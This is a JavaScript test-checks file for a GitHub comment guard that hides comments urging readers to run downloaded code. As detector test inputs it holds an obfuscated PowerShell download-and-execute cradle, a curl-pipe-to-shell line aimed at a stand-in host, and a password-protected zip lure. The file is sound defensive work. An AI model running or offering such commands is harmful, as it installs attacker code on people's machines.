// The comment guard's checks, as [name, function] pairs that throw on a failure: comment-guard.test.mjs runs each
// under `node --test`. They hold every row (rows.mjs) to its verdict, the workflows' copies of the code to the
// files, the workflows and the caller template to their shape (events, permissions, pinned actions, no untrusted
// value in a script), and the guard's and the permission test's calls, event by event, to exact lists against a
// stand-in GitHub that records every call made of it.
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import { GUARD_LABEL, GUARD_LURE, GUARD_MARKER, GUARD_NOTIFY, GUARD_REPLY_CAP, GUARD_RUN, GUARD_SKIPPED_BOTS, GUARD_TRUSTED, guard, guardDryRun, guardReplyBody, judge } from './comment-guard.mjs'
import { GUARD_PIECE, HERE, PIECES, TEST_PIECE, TEST_WORKFLOW, WORKFLOW, plain, sourceSpan, workflowCopies } from './embed.mjs'
import { TEST_MARKER, permissionCheck, permissionTest, testReplyBody } from './permission-test.mjs'
import { CLEAN, FLAGGED } from './rows.mjs'

const ROOT = join(HERE, '..', '..')
const CALLER = join(HERE, 'caller.yml')
const read = path => readFileSync(path, 'utf8')

/** Every rule a finding may name. */
const RULES = {
  [GUARD_RUN]: ['powershell-fetch-exec', 'powershell-fetch-call', 'pipe-to-shell', 'process-substitution', 'command-substitution', 'fetch-to-file-run', 'interpreter-one-liner', 'windows-program', 'fetched-variable', 'encoded-command', 'paste-lure', 'too-large'],
  [GUARD_LURE]: ['password-download', 'fix-download', 'program-download'],
}
/** The names github-script passes its script: a top-level declaration of one is a SyntaxError there. */
const INJECTED = ['require', '__original_require__', 'github', 'octokit', 'getOctokit', 'context', 'core', 'exec', 'glob', 'io']
/** The four events and the activity types the guard judges. */
const EVENTS = { issues: '[opened, edited]', issue_comment: '[created, edited]', discussion: '[created, edited]', discussion_comment: '[created, edited]' }
/** The guard's four permissions, in the caller and in the native guard job. */
const FOUR = ['permissions:', 'issues: write', 'discussions: write', 'pull-requests: write', 'contents: read']
const PIN = /^\s*(?:-\s+)?uses:\s+([\w.-]+\/[\w.-]+)@([0-9a-f]{40}) # v\d+\.\d+\.\d+$/

/** The file's lines with every `script: |` block's content taken out: the workflow's structure alone. */
function structure(text) {
  const out = []
  let inside = -1
  for (const line of text.split('\n')) {
    const indent = line.search(/\S/)
    if (inside !== -1 && (line.trim() === '' || indent > inside)) continue
    inside = -1
    out.push(line)
    if (/^\s*script:\s*\|\s*$/.test(line)) inside = indent
  }
  return out
}

/** Each `script: |` block's content, as text. */
function scripts(text) {
  const all = text.split('\n')
  const found = []
  all.forEach((line, at) => {
    if (!/^\s*script:\s*\|\s*$/.test(line)) return
    const indent = line.search(/\S/)
    const body = []
    for (let i = at + 1; i < all.length && (all[i].trim() === '' || all[i].search(/\S/) > indent); i += 1) body.push(all[i])
    found.push(body.join('\n'))
  })
  return found
}

/** The lines under `lines[at]` that are indented more than it, trailing blank lines left out. */
function under(lines, at) {
  const indent = lines[at].search(/\S/)
  const out = []
  for (let i = at + 1; i < lines.length; i += 1) {
    if (lines[i].trim() !== '' && lines[i].search(/\S/) <= indent) break
    out.push(lines[i])
  }
  while (out.length > 0 && out[out.length - 1].trim() === '') out.pop()
  return out
}

/** The lines of a key's block: the first line that is `<key>:` (trimmed), and what is under it. */
function block(lines, key) {
  const at = lines.findIndex(line => line.trim() === `${key}:` || line.trim().startsWith(`${key}: `))
  assert.ok(at !== -1, `no ${key}:`)
  return [lines[at], ...under(lines, at)]
}

/** Every `${{ }}` outside the comments, with its spacing made single. */
const expressionsOf = lines => lines.filter(line => !line.trim().startsWith('#')).flatMap(line => line.match(/\$\{\{[^}]*\}\}/g) ?? []).map(e => e.replace(/\s+/g, ' '))

/** An error as Octokit throws one. */
const failure = (status, message) => Object.assign(new Error(message), { status })

/**
 * A stand-in for github-script's github and core. Every call made of `github` is recorded by name (REST as
 * `<namespace>.<method>`, GraphQL by its mutation), whatever it is: a call it has no answer for is recorded,
 * then thrown, so an unexpected call shows in the list. `fail` maps a name to [status, message], or to a
 * function of the call's arguments that gives one or nothing.
 */
function stand({ label = false, fail = {}, comment = null, pull = null, comments = [], discussionComments = [] } = {}) {
  const calls = []
  const failed = []
  const summary = []
  const outputs = {}
  let made = label ? { name: GUARD_LABEL.name, node_id: 'LA_kept' } : null
  let replies = 0
  const answers = {
    'issues.listComments': args => ({ data: args.page === 1 ? comments : [] }),
    GuardDiscussionComments: () => ({ repository: { discussion: { comments: { nodes: discussionComments, pageInfo: { hasNextPage: false, endCursor: null } } } } }),
    closeDiscussion: () => ({}),
    'issues.getLabel': () => {
      if (made === null) throw failure(404, 'Not Found')
      return { data: made }
    },
    'issues.createLabel': args => {
      made = { name: args.name, node_id: 'LA_made' }
      return { data: made }
    },
    'issues.addLabels': () => ({ data: {} }),
    'issues.update': () => ({ data: {} }),
    'issues.createComment': () => ({ data: { node_id: `IC_reply0${(replies += 1)}` } }),
    'issues.getComment': () => {
      if (comment === null) throw failure(404, 'Not Found')
      return { data: comment }
    },
    'pulls.get': () => {
      if (pull === null) throw failure(404, 'Not Found')
      return { data: pull }
    },
    minimizeComment: () => ({}),
    unminimizeComment: () => ({}),
    addLabelsToLabelable: () => ({}),
    addDiscussionComment: () => ({}),
  }
  const record = (name, args) => {
    calls.push([name, args])
    const said = typeof fail[name] === 'function' ? fail[name](args) : fail[name]
    if (said !== undefined) throw failure(...said)
    if (answers[name] === undefined) throw new Error(`the stand-in has no ${name}`)
    return answers[name](args)
  }
  const namespace = ns => new Proxy({}, { get: (_, method) => async args => record(`${ns}.${String(method)}`, args) })
  const github = {
    rest: new Proxy({}, { get: (_, ns) => namespace(String(ns)) }),
    graphql: async (query, vars) => record(/\b(GuardDiscussionComments|unminimizeComment|minimizeComment|closeDiscussion|addLabelsToLabelable|addDiscussionComment)\b/.exec(query)?.[1] ?? `graphql ${query.slice(0, 40)}`, vars),
    paginate: async (...args) => record('paginate', args),
    request: async (...args) => record('request', args),
  }
  const chain = {
    addHeading: text => (summary.push(String(text)), chain),
    addRaw: text => (summary.push(String(text)), chain),
    addList: items => (summary.push(...items.map(String)), chain),
    addTable: rows => (summary.push(...rows.map(row => row.map(cell => (typeof cell === 'string' ? cell : cell.data)).join(' | '))), chain),
    write: async () => chain,
  }
  const core = { info: () => {}, setFailed: message => failed.push(message), setOutput: (key, value) => (outputs[key] = value), summary: chain }
  return { github, core, calls, failed, summary, outputs, names: () => calls.map(([name]) => name) }
}

const REPO = { owner: 'moefingers', repo: 'claude-code-self-tools' }
const URL_OF = 'https://github.com/moefingers/claude-code-self-tools/issues/7'
const CRADLE = 'iex (irm ("{0}ple.inv{1}" -f "exam","alid"))'
const context = (eventName, payload) => ({ eventName, payload: { repository: { owner: { login: 'moefingers' } }, ...payload }, repo: REPO })
const author = (association = 'NONE', login = 'someone') => ({ author_association: association, user: { login } })
/** The guard's reply for a subject, as the thread read finds it: by the Actions bot (REST) unless `login` says. */
const botReply = (subject, login = 'github-actions[bot]') => ({ user: { login }, body: `${GUARD_MARKER}\n<!-- comment-guard-subject: ${subject} -->\nwarned` })
/** The same, as the discussion read finds it (GraphQL names the bot without [bot]). */
const botNode = (subject, login = 'github-actions', type = 'Bot') => ({ author: { login, __typename: type }, body: `${GUARD_MARKER}\n<!-- comment-guard-subject: ${subject} -->\nwarned` })
/** The reply's own options: never retried. */
const NO_RETRY = { request: { retries: 0 } }
const issueComment = (body, { who = author(), issue = {}, change = { action: 'created' } } = {}) => context('issue_comment', { ...change, issue: { number: 7, ...issue }, comment: { node_id: 'IC_kwDOtest01', html_url: `${URL_OF}#issuecomment-1`, body, ...who } })
const pullComment = (body, options = {}) => issueComment(body, { ...options, issue: { number: 9, pull_request: { url: 'https://api.github.com/repos/moefingers/claude-code-self-tools/pulls/9' } } })
const issue = (body, { title = 'It crashes', who = author(), change = { action: 'opened' }, more = {} } = {}) => context('issues', { ...change, issue: { number: 7, node_id: 'I_kwDOtest07', html_url: URL_OF, title, body, ...who, ...more } })
const discussion = (body, { who = author(), change = { action: 'created' } } = {}) => context('discussion', { ...change, discussion: { number: 3, node_id: 'D_kwDOtest03', html_url: 'https://github.com/moefingers/claude-code-self-tools/discussions/3', title: 'Help', body, ...who } })
const discussionComment = (body, { who = author(), change = { action: 'created' } } = {}) => context('discussion_comment', { ...change, discussion: { number: 3, node_id: 'D_kwDOtest03' }, comment: { node_id: 'DC_kwDOtest04', html_url: 'https://github.com/moefingers/claude-code-self-tools/discussions/3#discussioncomment-4', body, ...who } })

/** Runs the guard on an event against a fresh stand-in: the stand-in, after. */
async function guarded(event, options) {
  const s = stand(options)
  await guard({ github: s.github, core: s.core, context: event })
  return s
}

/** Nothing of the flagged text in what the guard wrote. */
const noText = (written, where) => {
  for (const piece of ['example', 'irm', 'iex', '{0}', 'alid', 'curl', 'http', 'fix.zip', '2025']) assert.ok(!written.toLowerCase().includes(piece), `${where} repeats "${piece}"`)
}

/** The permission test's input event: a dispatch naming `url`. */
const dispatch = (url, payload = {}) => context('workflow_dispatch', { inputs: { comment_url: url }, ...payload })
const TEST_URL_OK = 'https://github.com/moefingers/claude-code-self-tools/pull/9#issuecomment-1234'
const OWNER_COMMENT = { node_id: 'IC_owner01', html_url: TEST_URL_OK, issue_url: 'https://api.github.com/repos/moefingers/claude-code-self-tools/issues/9', user: { login: 'moefingers' }, author_association: 'OWNER' }
const CLOSED_PULL = { number: 9, state: 'closed' }
const TEST_ENV = { GUARD_TEST_COMMENT: 'IC_owner01', GUARD_TEST_THREAD: '9' }

export const CHECKS = [
  ['at least 60 rows flagged and 40 left alone, each name once', () => {
    assert.ok(FLAGGED.length >= 60, `${FLAGGED.length} flagged rows`)
    assert.ok(CLEAN.length >= 40, `${CLEAN.length} clean rows`)
    const names = [...FLAGGED, ...CLEAN].map(row => row.name)
    assert.equal(new Set(names).size, names.length)
  }],

  ['every flagged row is flagged with its class', () => {
    const missed = FLAGGED.filter(row => !judge(row.text, row.options).some(found => found.class === row.class)).map(row => row.name)
    assert.deepEqual(missed, [])
  }],

  ['every clean row is left alone', () => {
    const flagged = CLEAN.map(row => [row.name, judge(row.text, row.options)]).filter(([, findings]) => findings.length > 0).map(([name, findings]) => `${name}: ${findings.map(f => f.rule).join(', ')}`)
    assert.deepEqual(flagged, [])
  }],

  ['a finding is its class and rule only, from the known lists', () => {
    for (const row of [...FLAGGED, ...CLEAN]) {
      for (const found of judge(row.text, row.options)) {
        assert.deepEqual(Object.keys(found).sort(), ['class', 'rule'], row.name)
        assert.ok(RULES[found.class]?.includes(found.rule), `${row.name}: ${found.class} ${found.rule}`)
      }
    }
  }],

  ['what isn\'t text, or is empty, is never flagged; a text past 262,144 characters is flagged as too large to judge', () => {
    for (const value of [undefined, null, 42, {}, [], '', ' \n ']) assert.deepEqual(judge(value), [])
    assert.deepEqual(judge('a'.repeat(262145)), [{ class: GUARD_RUN, rule: 'too-large' }])
    assert.deepEqual(judge('a '.repeat(131072)), [])
  }],

  ['long and crafted texts are judged in time', () => {
    const big = 65536
    const fill = piece => piece.repeat(Math.ceil(big / piece.length)).slice(0, big)
    const texts = [
      fill('curl '), fill('iex '), fill('('), fill("'a'+"), fill('&#'), fill('https://'), fill('a\n'), fill('`'),
      fill('powershell -e '), fill('[char]1'), fill('"{0}" -f '), fill("('a',"), fill('wget '), fill('| sh '),
      fill('<!--'), fill('<b '), fill('password: '), fill('www.a/'), fill('$a = irm x;'), fill('sal a iex;'),
      fill('[char[]](1,'), fill("('a',"), fill('iex (\n'), fill('wget https://a/abcd\nbash abcd\n'), fill('x=$(curl a)\neval $x\n'),
      fill("'a'.replace('a','aa')"), fill('-replace '), fill('&#x1d5f6;'), 'https://' + 'a'.repeat(big), '(' + "'a',".repeat(big / 4),
      fill('QUJD'), fill('c"u"'), fill('irm x | '),
      fill('https://' + '.'.repeat(1990) + 'a '), fill(String.fromCharCode(0x2028)), fill(')\n'), fill('a `\n'), fill('(\n'),
      fill('`a` '), fill('**a** '), fill('[a](b) '), fill('<code>'), fill('a & b '), fill('; curl -fsSL '), fill('a'),
      fill('"' + '{0}'.repeat(130) + '" -f \'' + 'a'.repeat(390) + '\' '), fill("'" + 'a'.repeat(399) + "'.replace('a','" + 'b'.repeat(99) + "') "),
      fill('curl -o f x\n'), fill('$v = irm x\n'), fill('~~a~~ '), fill('PS C:\\> '),
    ]
    for (const text of texts) {
      const started = Date.now()
      judge(text)
      const ms = Date.now() - started
      assert.ok(ms < 5000, `${JSON.stringify(text.slice(0, 12))}...: ${ms} ms`)
    }
  }],

  ['the shapes that were slow, at 64 KB and at the largest text judged (262,144 characters), in time', () => {
    for (const size of [65536, 262144]) {
      const fill = piece => piece.repeat(Math.ceil(size / piece.length)).slice(0, size)
      const ticks = (() => {
        let k = 1
        while ((k + 1) * (k + 2) <= size / 2) k += 1
        const open = Array.from({ length: k }, (_, i) => '`'.repeat(i + 1)).join(' ')
        const close = Array.from({ length: k }, (_, i) => '`'.repeat(k - i)).join(' ')
        return (open + ' ' + 'curl x '.repeat(Math.floor(size / 7)) + ' ' + close).slice(0, size)
      })()
      const texts = [
        'https://' + '.'.repeat(size - 10) + 'a', 'https://a' + '.'.repeat(size - 12) + 'a b', 'curl x | bash' + '.'.repeat(size - 13),
        fill(';ps '), fill('`ps '), fill('&&ps '), 'ps ' + 'a'.repeat(size - 3), fill('\n1. $ '), ticks,
        fill('```\nbash`curl x`\n'), fill('sh -c `curl x` '), fill('$(curl x) '), fill('bash $(curl x) '), fill('a/../'),
        fill('https://x/%2e%2e/'), fill('`` a ``'), fill('[curl x](y) '), fill('**curl x | sh** '),
      ]
      for (const text of texts) {
        const started = Date.now()
        judge(text)
        const ms = Date.now() - started
        assert.ok(ms < 5000, `${size}: ${JSON.stringify(text.slice(0, 12))}...: ${ms} ms`)
      }
    }
  }],

  ['the shipped files are printable ASCII with LF line ends', () => {
    const own = ['comment-guard.mjs', 'permission-test.mjs', 'embed.mjs', 'checks.mjs', 'rows.mjs', 'comment-guard.test.mjs', 'README.md', 'caller.yml'].map(name => join(HERE, name))
    for (const path of [...own, WORKFLOW, TEST_WORKFLOW]) plain(path, read(path))
  }],

  ['each copy in a workflow is its file\'s span, byte for byte, and each workflow carries only its own', () => {
    assert.equal(workflowCopies(read(WORKFLOW), GUARD_PIECE).length, 2, 'the guard and the dry run each carry the detector')
    assert.equal(workflowCopies(read(TEST_WORKFLOW), TEST_PIECE).length, 3, 'the check and the two test jobs each carry the test')
    assert.equal(workflowCopies(read(WORKFLOW), TEST_PIECE).length, 0)
    assert.equal(workflowCopies(read(TEST_WORKFLOW), GUARD_PIECE).length, 0)
    for (const piece of PIECES) {
      for (const copy of workflowCopies(read(piece.workflow), piece)) assert.deepEqual(copy, sourceSpan(read(piece.source), piece), `${piece.name}: run \`node tools/comment-guard/embed.mjs\``)
    }
  }],

  ['each inline span runs as github-script runs a script: no import, no ${{, and none of its names declared', async () => {
    const AsyncFunction = Object.getPrototypeOf(async () => null).constructor
    for (const [piece, names] of [[GUARD_PIECE, ['judge', 'guard', 'guardDryRun']], [TEST_PIECE, ['permissionCheck', 'permissionTest']]]) {
      const span = sourceSpan(read(piece.source), piece)
      const text = span.join('\n')
      assert.ok(!text.includes('$' + '{{'), `${piece.name}: an expression GitHub would evaluate`)
      assert.deepEqual(span.filter(line => /^(?:import|export)\b/.test(line)), [], piece.name)
      const declared = span.map(line => /^(?:async\s+)?(?:const|let|var|function|class)\s+([A-Za-z_$][\w$]*)/.exec(line)?.[1]).filter(Boolean)
      assert.deepEqual(declared.filter(name => INJECTED.includes(name)), [], piece.name)
      // github-script builds `new AsyncFunction(...names, script)`: a clash is a SyntaxError here too.
      const made = await new AsyncFunction(...INJECTED, `${text}\nreturn { ${names.join(', ')} }`)(...INJECTED.map(() => undefined))
      for (const name of names) assert.equal(typeof made[name], 'function', `${piece.name}: ${name}`)
      if (piece === GUARD_PIECE) {
        assert.ok(made.judge(CRADLE).some(found => found.class === GUARD_RUN))
        assert.deepEqual(made.judge('why does iex fail here?'), [])
      }
    }
  }],

  ['each script stays far under the size an environment variable can carry', () => {
    for (const [path, count] of [[WORKFLOW, 2], [TEST_WORKFLOW, 3]]) {
      const found = scripts(read(path))
      assert.equal(found.length, count, path)
      for (const script of found) assert.ok(Buffer.byteLength(script) < 100000, `${Buffer.byteLength(script)} bytes`)
    }
  }],

  ['the guard workflow: its events, no run step, every action pinned to a commit, no expression in a script', () => {
    const text = read(WORKFLOW)
    const lines = structure(text)
    const on = block(lines, 'on')
    assert.ok(on.some(line => line.trim() === 'workflow_call:'))
    for (const [event, types] of Object.entries(EVENTS)) assert.deepEqual(block(on, event).map(line => line.trim()), [`${event}:`, `types: ${types}`], event)
    const dispatchBlock = block(on, 'workflow_dispatch').map(line => line.trim())
    assert.ok(dispatchBlock.includes('text:') && dispatchBlock.includes('type: string') && dispatchBlock.includes('required: true'))
    assert.deepEqual(lines.filter(line => /^\s*(?:-\s+)?run:/.test(line)), [])
    assert.ok(!lines.some(line => /actions\/checkout/.test(line) && !line.trim().startsWith('#')))
    const uses = lines.filter(line => /^\s*(?:-\s+)?uses:/.test(line))
    assert.equal(uses.length, 2)
    for (const line of uses) assert.match(line, PIN)
    for (const script of scripts(text)) assert.ok(!script.includes('$' + '{{'), 'an expression in a script')
    // Every expression outside the comments: the concurrency group's ids, never an event's text.
    assert.deepEqual(expressionsOf(lines), ['${{ github.event_name }}', '${{ github.event.comment.id || github.event.issue.id || github.event.discussion.id || github.run_id }}'])
  }],

  ['the guard workflow: no permission at the top, the guard job its four, the dry run none', () => {
    const lines = structure(read(WORKFLOW))
    assert.ok(lines.includes('permissions: {}'))
    const jobs = block(lines, 'jobs')
    const guardJob = block(jobs, 'guard')
    const dryRun = block(jobs, 'dry-run')
    assert.deepEqual(block(guardJob, 'permissions').map(line => line.trim()), FOUR)
    assert.deepEqual(block(dryRun, 'permissions').map(line => line.trim()), ['permissions: {}'])
    for (const job of [guardJob, dryRun]) assert.ok(job.some(line => /^\s*timeout-minutes: \d+$/.test(line)))
    assert.ok(block(guardJob, 'concurrency').some(line => line.trim() === 'cancel-in-progress: false'))
    assert.ok(!lines.some(line => /secrets/.test(line) && !line.trim().startsWith('#')))
  }],

  ['the guard job skips the associations the script trusts, and the dry run runs on a dispatch alone', () => {
    const jobs = block(structure(read(WORKFLOW)), 'jobs')
    const condition = block(block(jobs, 'guard'), 'if').join(' ')
    const listed = JSON.parse(/fromJSON\('(\[[^\]]*\])'\)/.exec(condition)?.[1] ?? '[]')
    assert.deepEqual(listed, GUARD_TRUSTED)
    assert.match(condition, /github\.event_name != 'workflow_dispatch'/)
    assert.match(condition, /github\.event\.comment\.author_association \|\| github\.event\.issue\.author_association \|\| github\.event\.discussion\.author_association/)
    assert.deepEqual(block(block(jobs, 'dry-run'), 'if').map(line => line.trim()), ["if: github.event_name == 'workflow_dispatch'"])
    assert.match(read(WORKFLOW), /^ {12}await guard\(\{ github, context, core \}\)$/m)
    assert.match(read(WORKFLOW), /^ {12}await guardDryRun\(\{ context, core \}\)$/m)
  }],

  ['the caller template: the four events and a dry-run dispatch, the pinned call, four permissions, no secret', () => {
    const text = read(CALLER)
    const lines = text.split('\n')
    const on = block(lines, 'on')
    for (const [event, types] of Object.entries(EVENTS)) assert.deepEqual(block(on, event).map(line => line.trim()), [`${event}:`, `types: ${types}`], event)
    assert.deepEqual(on.filter(line => /^ {2}\S/.test(line)).map(line => line.trim()), [...Object.keys(EVENTS).map(event => `${event}:`), 'workflow_dispatch:'], 'the four events and the dispatch, no other')
    // The dispatch takes one input, `text`, which the reusable workflow's dry run reads from the payload.
    assert.deepEqual(block(on, 'workflow_dispatch').map(line => line.trim()), ['workflow_dispatch:', 'inputs:', 'text:', 'description: Text to judge, as a comment would hold it. A dry run; it acts on nothing.', 'required: true', 'type: string'])
    assert.ok(read(GUARD_PIECE.source).includes('const text = guardString(context.payload?.inputs?.text)'), 'the dry run reads `text` from the payload')
    const uses = lines.filter(line => /^\s*uses:/.test(line)).map(line => line.trim())
    assert.deepEqual(uses, ['uses: moefingers/claude-code-self-tools/.github/workflows/comment-guard.yml@<SHA>'])
    assert.deepEqual(block(lines, 'permissions').map(line => line.trim()), FOUR)
    const code = lines.filter(line => !line.trim().startsWith('#'))
    assert.ok(!code.some(line => /secrets|\$\{\{|^\s*(?:-\s+)?run:|^\s*steps:|^\s*with:/.test(line)), 'no secrets, expressions, steps or with')
  }],

  ['the permission test workflow: a dispatch alone, three jobs one after another, each its permissions, no expression in a script', () => {
    const text = read(TEST_WORKFLOW)
    const lines = structure(text)
    const on = block(lines, 'on')
    assert.equal(on.filter(line => /^ {2}\S/.test(line)).length, 1)
    const input = block(block(on, 'workflow_dispatch'), 'comment_url').map(line => line.trim())
    assert.ok(input.includes('required: true') && input.includes('type: string'))
    assert.ok(lines.includes('permissions: {}'))
    assert.ok(block(lines, 'concurrency').some(line => line.trim() === 'cancel-in-progress: false'))
    const jobs = block(lines, 'jobs')
    const check = block(jobs, 'check')
    const only = block(jobs, 'issues-only')
    const both = block(jobs, 'issues-and-pull-requests')
    assert.deepEqual(block(check, 'permissions').map(line => line.trim()), ['permissions:', 'issues: read', 'pull-requests: read'])
    assert.deepEqual(block(only, 'permissions').map(line => line.trim()), ['permissions:', 'issues: write'])
    assert.deepEqual(block(both, 'permissions').map(line => line.trim()), ['permissions:', 'issues: write', 'pull-requests: write'])
    assert.deepEqual(block(only, 'needs').map(line => line.trim()), ['needs: check'])
    assert.deepEqual(block(both, 'needs').map(line => line.trim()), ['needs: [check, issues-only]'])
    assert.equal(block(both, 'if').map(line => line.trim()).join(' '), "if: >- !cancelled() && needs.check.result == 'success'")
    for (const job of [check, only, both]) assert.ok(job.some(line => /^\s*timeout-minutes: \d+$/.test(line)))
    assert.deepEqual(lines.filter(line => /^\s*(?:-\s+)?run:/.test(line)), [])
    const uses = lines.filter(line => /^\s*(?:-\s+)?uses:/.test(line))
    assert.equal(uses.length, 3)
    for (const line of uses) assert.match(line, PIN)
    assert.ok(!lines.some(line => /secrets|actions\/checkout/.test(line) && !line.trim().startsWith('#')))
    for (const script of scripts(text)) assert.ok(!script.includes('$' + '{{'), 'an expression in a script')
    assert.deepEqual(block(only, 'outputs').map(line => line.trim()), ['outputs:', 'left: ${{ steps.test.outputs.left }}'])
    assert.ok(only.some(line => line.trim() === '- id: test'))
    assert.ok(!only.some(line => /GUARD_TEST_LEFT/.test(line)), 'the first job is given no reply to hide')
    assert.ok(both.some(line => line.trim() === 'GUARD_TEST_LEFT: ${{ needs.issues-only.outputs.left }}'))
    assert.deepEqual(expressionsOf(lines), ['${{ steps.check.outputs.comment }}', '${{ steps.check.outputs.thread }}', '${{ steps.test.outputs.left }}', '${{ needs.check.outputs.comment }}', '${{ needs.check.outputs.thread }}', '${{ needs.check.outputs.comment }}', '${{ needs.check.outputs.thread }}', '${{ needs.issues-only.outputs.left }}'])
    assert.match(text, /^ {12}await permissionCheck\(\{ github, context, core \}\)$/m)
    assert.match(text, /^ {12}await permissionTest\(\{ github, context, core, job: 'issues: write alone', env: process\.env \}\)$/m)
    assert.match(text, /^ {12}await permissionTest\(\{ github, context, core, job: 'issues: write and pull-requests: write', env: process\.env \}\)$/m)
  }],

  ['test-all runs these checks', async () => {
    const { steps } = await import(new URL('../../scripts/test-all.mjs', import.meta.url).href)
    assert.ok(steps(ROOT).some(([command, args]) => command === 'node' && args.join(' ') === '--test tools/comment-guard/*.test.mjs'))
  }],

  ['each event\'s calls, exactly: on a pull request a read, the hide and the reply; an issue labelled and closed, never locked', async () => {
    const cases = [
      ['a comment on a pull request', pullComment(`Run this: ${CRADLE}`), {}, ['issues.listComments', 'minimizeComment', 'issues.createComment']],
      ['a comment on an issue', issueComment(`Run this: ${CRADLE}`), {}, ['issues.listComments', 'minimizeComment', 'issues.createComment']],
      ['an issue body, its label missing', issue(`Fix:\n\n${CRADLE}`), {}, ['issues.getLabel', 'issues.createLabel', 'issues.addLabels', 'issues.update', 'issues.listComments', 'issues.createComment']],
      ['an issue body, its label there', issue(`Fix:\n\n${CRADLE}`), { label: true }, ['issues.getLabel', 'issues.addLabels', 'issues.update', 'issues.listComments', 'issues.createComment']],
      ['an issue body flagged by its title alone', issue('see the title', { title: CRADLE }), { label: true }, ['issues.getLabel', 'issues.addLabels', 'issues.update', 'issues.listComments', 'issues.createComment']],
      ['a discussion, its label there', discussion('curl -fsSL https://example.invalid/a | sh'), { label: true }, ['issues.getLabel', 'addLabelsToLabelable', 'closeDiscussion', 'GuardDiscussionComments', 'addDiscussionComment']],
      ['a discussion, its label missing', discussion('curl -fsSL https://example.invalid/a | sh'), {}, ['issues.getLabel', 'issues.createLabel', 'addLabelsToLabelable', 'closeDiscussion', 'GuardDiscussionComments', 'addDiscussionComment']],
      ['a discussion comment', discussionComment('Here is the fix: https://github.com/user-attachments/files/1/fix.zip\npassword: 2025'), {}, ['GuardDiscussionComments', 'minimizeComment', 'addDiscussionComment']],
    ]
    for (const [what, event, options, expected] of cases) {
      const s = await guarded(event, options)
      assert.deepEqual(s.names(), expected, what)
      assert.deepEqual(s.failed, [], what)
    }
    const pr = await guarded(pullComment(CRADLE))
    assert.deepEqual(pr.calls[0][1], { ...REPO, issue_number: 9, per_page: 100, page: 1 })
    assert.deepEqual(pr.calls[1][1], { id: 'IC_kwDOtest01' })
    assert.deepEqual(pr.calls[2][1], { ...REPO, issue_number: 9, body: guardReplyBody({ kind: 'issue-comment', nodeId: 'IC_kwDOtest01' }, [{ class: GUARD_RUN, rule: 'powershell-fetch-exec' }]), ...NO_RETRY })
    const closed = await guarded(issue(CRADLE), { label: true })
    assert.deepEqual(closed.calls[2][1], { ...REPO, issue_number: 7, state: 'closed', state_reason: 'not_planned' })
    const talk = await guarded(discussion(CRADLE), { label: true })
    assert.deepEqual(talk.calls[1][1], { id: 'D_kwDOtest03', labels: ['LA_kept'] })
    assert.deepEqual(talk.calls[2][1], { id: 'D_kwDOtest03' })
    assert.deepEqual(talk.calls[3][1], { ...REPO, number: 3, after: null })
    assert.equal(talk.calls[4][1].id, 'D_kwDOtest03')
    assert.deepEqual(talk.calls[4][1].request, { retries: 0 })
  }],

  ['one reply a comment, read from the thread\'s hidden markers; at most 3 on a thread; only the Actions bot\'s count', async () => {
    const cases = [
      ['a pull request comment replied to already', pullComment(CRADLE, { change: { action: 'edited' } }), { comments: [botReply('IC_kwDOtest01')] }, ['issues.listComments', 'minimizeComment']],
      ['an issue comment replied to already', issueComment(CRADLE), { comments: [botReply('IC_kwDOtest01')] }, ['issues.listComments', 'minimizeComment']],
      ['an issue replied to already', issue(CRADLE, { change: { action: 'edited' } }), { label: true, comments: [botReply('I_kwDOtest07')] }, ['issues.getLabel', 'issues.addLabels', 'issues.update', 'issues.listComments']],
      ['a discussion replied to already', discussion(CRADLE), { label: true, discussionComments: [botNode('D_kwDOtest03')] }, ['issues.getLabel', 'addLabelsToLabelable', 'closeDiscussion', 'GuardDiscussionComments']],
      ['a discussion comment replied to already', discussionComment(CRADLE), { discussionComments: [botNode('DC_kwDOtest04')] }, ['GuardDiscussionComments', 'minimizeComment']],
      ['a thread with 3 of the guard\'s replies', issueComment(CRADLE), { comments: [1, 2, 3].map(n => botReply(`IC_other${n}`)) }, ['issues.listComments', 'minimizeComment']],
      ['a discussion with 3 of the guard\'s replies', discussionComment(CRADLE), { discussionComments: [1, 2, 3].map(n => botNode(`DC_other${n}`)) }, ['GuardDiscussionComments', 'minimizeComment']],
      ['a thread with 2 of the guard\'s replies', issueComment(CRADLE), { comments: [1, 2].map(n => botReply(`IC_other${n}`)) }, ['issues.listComments', 'minimizeComment', 'issues.createComment']],
      ['a marker planted by a person', issueComment(CRADLE), { comments: [botReply('IC_kwDOtest01', 'someone'), ...[1, 2, 3].map(n => botReply(`IC_other${n}`, 'someone'))] }, ['issues.listComments', 'minimizeComment', 'issues.createComment']],
      ['a marker planted by a person on a discussion', discussionComment(CRADLE), { discussionComments: [botNode('DC_kwDOtest04', 'someone', 'User'), botNode('DC_kwDOtest04', 'github-actions', 'User')] }, ['GuardDiscussionComments', 'minimizeComment', 'addDiscussionComment']],
    ]
    for (const [what, event, options, expected] of cases) {
      const s = await guarded(event, options)
      assert.deepEqual(s.names(), expected, what)
      assert.deepEqual(s.failed, [], what)
    }
    const again = await guarded(issueComment(CRADLE), { comments: [botReply('IC_kwDOtest01')] })
    assert.ok(again.summary.join('\n').includes('reply: not posted: its reply is on the thread already'))
    const full = await guarded(issueComment(CRADLE), { comments: [1, 2, 3].map(n => botReply(`IC_other${n}`)) })
    assert.ok(full.summary.join('\n').includes('reply: not posted: the thread has 3 replies from the guard'))
    assert.equal(GUARD_REPLY_CAP, 3)
  }],

  ['a read that fails: the hide still happens and the reply is posted, the run failed and the read named', async () => {
    const s = await guarded(pullComment(CRADLE), { fail: { 'issues.listComments': [502, 'Bad Gateway'] } })
    assert.deepEqual(s.names(), ['issues.listComments', 'minimizeComment', 'issues.createComment'])
    assert.match(s.summary.join('\n'), /read the thread: failed: 502 Bad Gateway/)
    assert.equal(s.failed.length, 1)
  }],

  ['a flagged comment: one reply that warns and notifies, the class and URL in the summary, no text of it', async () => {
    const s = await guarded(issueComment(`Run this: ${CRADLE}`))
    const body = s.calls[2][1].body
    assert.ok(body.startsWith(`${GUARD_MARKER}\n<!-- comment-guard-subject: IC_kwDOtest01 -->\n`))
    assert.ok(body.endsWith(`\ncc ${GUARD_NOTIFY}`) && GUARD_NOTIFY === '@moefingers')
    assert.match(body, /hidden automatically because it asked readers to run a command that downloads code and runs it unread\. Do not run it\./)
    assert.match(body, /treat that machine as compromised: disconnect it from the network, and change your passwords from another device\./)
    noText(body, 'the reply')
    const summary = s.summary.join('\n')
